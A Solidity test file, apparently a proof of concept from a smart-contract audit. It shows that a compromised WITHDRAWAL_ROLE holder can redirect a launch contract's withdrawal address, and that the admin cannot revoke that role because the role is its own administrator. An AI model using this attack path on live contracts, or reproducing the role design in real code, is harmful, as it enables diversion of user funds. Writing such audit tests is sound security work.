// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_14_L03_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(testWithdrawalAddress);
        _protocol(address(launch));

        _setupCompletedGroup();

        // Before attack: admin can grant a role administered by DEFAULT_ADMIN_ROLE
        bytes memory dataBefore = abi.encodeWithSelector(
            launch.grantRole.selector, keccak256("MANAGER_ROLE"), address(0xBEEF)
        );
        vm.prank(admin.addr);
        bool okBefore = _probe("grantRole", address(launch), dataBefore);
        assertTrue(okBefore, "legit grant failed before");

        // Attacker: compromised withdrawal role member changes withdrawal address
        vm.prank(testWithdrawalAddress);
        launch.setWithdrawalAddress(address(0xBAD));

        // After attack: admin cannot recover by granting WITHDRAWAL_ROLE
        // because WITHDRAWAL_ROLE is its own role admin (set in initialize)
        bytes memory dataAfter = abi.encodeWithSelector(
            launch.grantRole.selector, keccak256("WITHDRAWAL_ROLE"), address(0xBEEF)
        );
        vm.prank(admin.addr);
        bool okAfter = _probe("grantRole", address(launch), dataAfter);
        assertFalse(okAfter, "admin recovered withdrawal role");
    }

    function _setupCompletedGroup() private {
        _setupLaunchGroup();
        bytes32[] memory ids = new bytes32[](1);
        ids[0] = testLaunchParticipationId;
        address[] memory users = new address[](1);
        users[0] = user1;
        _setupParticipations(ids, users);

        vm.prank(operator);
        launch.finalizeWinners(testLaunchGroupId, ids);

        vm.prank(manager);
        launch.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.COMPLETED);
    }
}
